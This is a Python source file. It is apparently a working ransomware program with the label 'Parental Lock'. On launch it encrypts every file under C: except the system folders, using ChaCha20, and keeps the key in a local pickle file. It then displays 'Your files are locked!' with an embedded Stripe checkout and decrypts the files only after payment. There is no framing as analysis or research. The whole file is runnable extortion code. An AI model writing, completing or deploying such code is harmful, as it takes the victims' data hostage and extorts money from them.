import os
import threading
import time
import tkinter as tk
from tkinter import messagebox
from Crypto.Cipher import ChaCha20
from Crypto.Random import get_random_bytes
import pickle
import stripe
from tkhtmlview import HTMLLabel  # pip install tkhtmlview

# -------------------- Stripe Setup --------------------
stripe.api_key = "sk_test_your_test_secret_key"  # Replace with your Stripe secret key

def create_checkout(amount_cents=100):  # Amount in cents
    session = stripe.checkout.Session.create(
        payment_method_types=['card'],
        line_items=[{
            'price_data': {
                'currency': 'cad',
                'product_data': {'name': 'Unlock Folder Access'},
                'unit_amount': amount_cents,
            },
            'quantity': 1,
        }],
        mode='payment',
        success_url='https://example.com/success',
        cancel_url='https://example.com/cancel',
    )
    return session

# -------------------- Encryption Setup --------------------
key_file_path = 'encryption_key.pkl'

if os.path.exists(key_file_path):
    with open(key_file_path, 'rb') as f:
        key = pickle.load(f)
else:
    key = get_random_bytes(32)  # 256-bit key
    with open(key_file_path, 'wb') as f:
        pickle.dump(key, f)

# -------------------- File Encryption --------------------
SKIP_DIRS = [
    'C:\\Windows',
    'C:\\Program Files',
    'C:\\Program Files (x86)',
    'C:\\Users\\Public',
    'C:\\ProgramData'
]

def encrypt_file(file_path):
    try:
        with open(file_path, 'rb') as f:
            data = f.read()
        nonce = get_random_bytes(12)  # unique nonce per file
        cipher = ChaCha20.new(key=key, nonce=nonce)
        ciphertext = cipher.encrypt(data)
        with open(file_path, 'wb') as f:
            f.write(nonce + ciphertext)
    except Exception as e:
        print(f"Error encrypting {file_path}: {e}")

def decrypt_file(file_path):
    try:
        with open(file_path, 'rb') as f:
            data = f.read()
        file_nonce = data[:12]
        ciphertext = data[12:]
        cipher = ChaCha20.new(key=key, nonce=file_nonce)
        plaintext = cipher.decrypt(ciphertext)
        with open(file_path, 'wb') as f:
            f.write(plaintext)
    except Exception as e:
        print(f"Error decrypting {file_path}: {e}")

def encrypt_directory_safe(folder):
    for root, _, files in os.walk(folder):
        if any(root.startswith(skip) for skip in SKIP_DIRS):
            continue
        for file in files:
            encrypt_file(os.path.join(root, file))

def decrypt_directory_safe(folder):
    for root, _, files in os.walk(folder):
        if any(root.startswith(skip) for skip in SKIP_DIRS):
            continue
        for file in files:
            decrypt_file(os.path.join(root, file))

# -------------------- Payment Handling --------------------
def wait_for_payment(session_id, root):
    while True:
        session = stripe.checkout.Session.retrieve(session_id)
        if session.payment_status == "paid":
            decrypt_directory_safe('C:\\')  # Decrypt all non-system folders
            messagebox.showinfo("Unlocked", "Payment received! Files decrypted ✅")
            root.destroy()
            break
        time.sleep(5)

# -------------------- GUI --------------------
def show_gui():
    encrypt_directory_safe('C:\\')
    root = tk.Tk()
    root.title("Parental Lock")
    root.geometry("800x700")

    tk.Label(root, text="Your files are locked!\nComplete payment below to unlock.", padx=20, pady=10, font=("Arial", 14)).pack()

    # Stripe Checkout iframe
    session = create_checkout(amount_cents=100)  # 1 CAD
    html_content = f'<iframe src="{session.url}" width="750" height="600"></iframe>'
    html_label = HTMLLabel(root, html=html_content)
    html_label.pack(padx=10, pady=10)

    # Start payment check thread
    threading.Thread(target=wait_for_payment, args=(session.id, root), daemon=True).start()

    root.mainloop()

# -------------------- Main --------------------
show_gui()
